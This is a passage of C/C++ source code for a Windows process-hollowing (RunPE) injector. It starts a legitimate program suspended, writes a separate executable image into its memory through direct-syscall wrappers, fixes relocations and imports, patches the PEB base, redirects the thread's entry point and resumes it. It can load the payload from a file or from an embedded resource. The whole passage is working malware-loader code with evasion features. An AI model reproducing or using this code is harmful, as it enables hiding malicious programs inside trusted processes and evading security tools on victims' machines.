	lpImageNTHeader64->OptionalHeader.Subsystem = targetSubsystem;

    status = SW4_NtWriteVirtualMemory(
        lpPI->hProcess,
        lpAllocAddress,
        (PVOID)lpImage,
        lpImageNTHeader64->OptionalHeader.SizeOfHeaders,
        &bytesWritten
    );
    if (!NT_SUCCESS(status)) {
        printf("[-] NtWriteVirtualMemory (Headers) failed: 0x%08X\n", status);
        return FALSE;
    }
    printf("[+] Headers written at: 0x%p\n", lpAllocAddress);

    const IMAGE_DATA_DIRECTORY ImageDataReloc = GetRelocAddress64(lpImage);
    PIMAGE_SECTION_HEADER lpImageRelocSection = nullptr;

    for (int i = 0; i < lpImageNTHeader64->FileHeader.NumberOfSections; i++) {
        const auto lpImageSectionHeader = (PIMAGE_SECTION_HEADER)(
            (uintptr_t)lpImageNTHeader64 +
            4 + sizeof(IMAGE_FILE_HEADER) +
            lpImageNTHeader64->FileHeader.SizeOfOptionalHeader +
            (i * sizeof(IMAGE_SECTION_HEADER))
        );

        if (ImageDataReloc.VirtualAddress >= lpImageSectionHeader->VirtualAddress &&
            ImageDataReloc.VirtualAddress < (lpImageSectionHeader->VirtualAddress + lpImageSectionHeader->Misc.VirtualSize)) {
            lpImageRelocSection = lpImageSectionHeader;
        }

        status = SW4_NtWriteVirtualMemory(
            lpPI->hProcess,
            (LPVOID)((UINT64)lpAllocAddress + lpImageSectionHeader->VirtualAddress),
            (LPVOID)((UINT64)lpImage + lpImageSectionHeader->PointerToRawData),
            lpImageSectionHeader->SizeOfRawData,
            &bytesWritten
        );
        if (!NT_SUCCESS(status)) {
            printf("[-] NtWriteVirtualMemory (Section %s) failed: 0x%08X\n", (LPSTR)lpImageSectionHeader->Name, status);
            return FALSE;
        }
        printf("[+] Section %s written at: 0x%p\n", (LPSTR)lpImageSectionHeader->Name,
               (LPVOID)((UINT64)lpAllocAddress + lpImageSectionHeader->VirtualAddress));
    }

    if (lpImageRelocSection == nullptr) {
        printf("[-] Could not find relocation section.\n");
        return FALSE;
    }
    printf("[+] Relocation section: %s\n", (char*)lpImageRelocSection->Name);

    DWORD RelocOffset = 0;
    while (RelocOffset < ImageDataReloc.Size) {
        const auto lpImageBaseRelocation = (PIMAGE_BASE_RELOCATION)(
            (DWORD64)lpImage + lpImageRelocSection->PointerToRawData + RelocOffset
        );
        RelocOffset += sizeof(IMAGE_BASE_RELOCATION);
        const DWORD NumberOfEntries = (lpImageBaseRelocation->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(IMAGE_RELOCATION_ENTRY);

        for (DWORD i = 0; i < NumberOfEntries; i++) {
            const auto lpImageRelocationEntry = (PIMAGE_RELOCATION_ENTRY)(
                (DWORD64)lpImage + lpImageRelocSection->PointerToRawData + RelocOffset
            );
            RelocOffset += sizeof(IMAGE_RELOCATION_ENTRY);

            if (lpImageRelocationEntry->Type == 0)
                continue;

            const DWORD64 AddressLocation = (DWORD64)lpAllocAddress + lpImageBaseRelocation->VirtualAddress + lpImageRelocationEntry->Offset;
            DWORD64 PatchedAddress = 0;

            status = SW4_NtReadVirtualMemory(
                lpPI->hProcess,
                (PVOID)AddressLocation,
                &PatchedAddress,
                sizeof(DWORD64),
                &bytesRead
            );
            if (!NT_SUCCESS(status)) {
                printf("[-] NtReadVirtualMemory (reloc) failed: 0x%08X\n", status);
                return FALSE;
            }

            PatchedAddress += DeltaImageBase;

            status = SW4_NtWriteVirtualMemory(
                lpPI->hProcess,
                (PVOID)AddressLocation,
                &PatchedAddress,
                sizeof(DWORD64),
                &bytesWritten
            );
            if (!NT_SUCCESS(status)) {
                printf("[-] NtWriteVirtualMemory (reloc) failed: 0x%08X\n", status);
                return FALSE;
            }
        }
    }
    printf("[+] Relocations done.\n");

    if (!ResolveImports64(lpPI->hProcess, (ULONG_PTR)lpAllocAddress, (BYTE*)lpImage)) {
        printf("[-] Import resolution failed.\n");
        return FALSE;
    }

    CONTEXT CTX = {};
    CTX.ContextFlags = CONTEXT_FULL;
    status = SW4_NtGetContextThread(lpPI->hThread, &CTX);
    if (!NT_SUCCESS(status)) {
        printf("[-] NtGetContextThread failed: 0x%08X\n", status);
        return FALSE;
    }

    status = SW4_NtWriteVirtualMemory(
        lpPI->hProcess,
        (LPVOID)(CTX.Rdx + 0x10),
        &lpImageNTHeader64->OptionalHeader.ImageBase,
        sizeof(DWORD64),
        &bytesWritten
    );
    if (!NT_SUCCESS(status)) {
        printf("[-] NtWriteVirtualMemory (PEB) failed: 0x%08X\n", status);
        return FALSE;
    }

    CTX.Rcx = (DWORD64)lpAllocAddress + lpImageNTHeader64->OptionalHeader.AddressOfEntryPoint;

    status = SW4_NtSetContextThread(lpPI->hThread, &CTX);
    if (!NT_SUCCESS(status)) {
        printf("[-] NtSetContextThread failed: 0x%08X\n", status);
        return FALSE;
    }

    status = SW4_NtResumeThread(lpPI->hThread, NULL);
    if (!NT_SUCCESS(status)) {
        printf("[-] NtResumeThread failed: 0x%08X\n", status);
        return FALSE;
    }

    return TRUE;
}

static DWORD GetProcessSubsystem(HANDLE hProcess) {
    wchar_t path[MAX_PATH];
    DWORD size = MAX_PATH;
    if (!QueryFullProcessImageNameW(hProcess, 0, path, &size))
        return IMAGE_SUBSYSTEM_WINDOWS_GUI; // fallback

    HANDLE hFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return IMAGE_SUBSYSTEM_WINDOWS_GUI;

    HANDLE hMapping = CreateFileMappingW(hFile, NULL, PAGE_READONLY, 0, 0, NULL);
    CloseHandle(hFile);
    if (!hMapping)
        return IMAGE_SUBSYSTEM_WINDOWS_GUI;

    LPVOID pView = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hMapping);
    if (!pView)
        return IMAGE_SUBSYSTEM_WINDOWS_GUI;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pView;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pView + pDos->e_lfanew);
    DWORD subsystem = pNt->OptionalHeader.Subsystem;

    UnmapViewOfFile(pView);
    return subsystem;
}

BOOL InjectPE(const wchar_t* targetProcessPath, LPVOID peImage, DWORD peSize) {
    if (!IsValidPE(peImage)) {
        printf("[-] Invalid PE image.\n");
        return FALSE;
    }

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {0};
    BOOL created = CreateProcessW(targetProcessPath, NULL, NULL, NULL, TRUE,
                                  CREATE_SUSPENDED, NULL, NULL, &si, &pi);
    if (!created) {
        printf("[-] Failed to create target process. Error: %d\n", GetLastError());
        return FALSE;
    }

    BOOL isSource32 = IsPE32(peImage);
    BOOL isTarget32 = FALSE;
    IsWow64Process(pi.hProcess, &isTarget32);

    if (isSource32 != isTarget32) {
        printf("[-] Architecture mismatch.\n");
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    BOOL hasReloc = isSource32 ? HasRelocation32(peImage) : HasRelocation64(peImage);
    BOOL success = FALSE;

    if (isSource32 && !hasReloc)
        success = RunPE32(&pi, peImage);
    else if (isSource32 && hasReloc)
        success = RunPEReloc32(&pi, peImage);
    else if (!isSource32 && !hasReloc)
        success = RunPE64(&pi, peImage);
    else if (!isSource32 && hasReloc)
        success = RunPEReloc64(&pi, peImage);

    if (success) {
        printf("[+] Injection successful.\n");
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return TRUE;
    } else {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
}

LPVOID LoadResourceToMemory(DWORD resId, DWORD* outSize) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(resId), MAKEINTRESOURCEW(10));
    if (!hRes) return nullptr;
    HGLOBAL hData = LoadResource(NULL, hRes);
    DWORD size = SizeofResource(NULL, hRes);
    void* data = LockResource(hData);
    LPVOID copy = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, size);
    if (copy) memcpy(copy, data, size);
    if (outSize) *outSize = size;
    return copy;
}

BOOL InjectPEWithHandle(
    const wchar_t* targetProcessPath,
    LPVOID peImage,
    DWORD peSize,
    HANDLE* phProcess
) {
    if (!IsValidPE(peImage)) {
        printf("[-] Invalid PE image.\n");
        return FALSE;
    }

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {0};
    BOOL created = CreateProcessW(targetProcessPath, NULL, NULL, NULL, TRUE,
                                  CREATE_SUSPENDED, NULL, NULL, &si, &pi);
    if (!created) {
        printf("[-] Failed to create target process. Error: %d\n", GetLastError());
        return FALSE;
    }

    BOOL isSource32 = IsPE32(peImage);
    BOOL isTarget32 = FALSE;
    IsWow64Process(pi.hProcess, &isTarget32);

    if (isSource32 != isTarget32) {
        printf("[-] Architecture mismatch.\n");
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    BOOL hasReloc = isSource32 ? HasRelocation32(peImage) : HasRelocation64(peImage);
    BOOL success = FALSE;

    if (isSource32 && !hasReloc)
        success = RunPE32(&pi, peImage);
    else if (isSource32 && hasReloc)
        success = RunPEReloc32(&pi, peImage);
    else if (!isSource32 && !hasReloc)
        success = RunPE64(&pi, peImage);
    else if (!isSource32 && hasReloc)
        success = RunPEReloc64(&pi, peImage);

    if (success) {
        printf("[+] Injection successful.\n");
        if (phProcess) {
            *phProcess = pi.hProcess;
        } else {
            CloseHandle(pi.hProcess);
        }
        CloseHandle(pi.hThread);
        return TRUE;
    } else {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
}

BOOL InjectPEFromFileWithHandle(
    const wchar_t* targetProcessPath,
    const wchar_t* peFilePath,
    HANDLE* phProcess
) {
    HANDLE hFile = CreateFileW(peFilePath, GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open PE file.\n");
        return FALSE;
    }

    DWORD fileSize = GetFileSize(hFile, NULL);
    LPVOID peImage = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, fileSize);
    if (!peImage) {
        CloseHandle(hFile);
        return FALSE;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, peImage, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        HeapFree(GetProcessHeap(), 0, peImage);
        CloseHandle(hFile);
        return FALSE;
    }
    CloseHandle(hFile);

    BOOL result = InjectPEWithHandle(targetProcessPath, peImage, fileSize, phProcess);
    HeapFree(GetProcessHeap(), 0, peImage);
    return result;
}
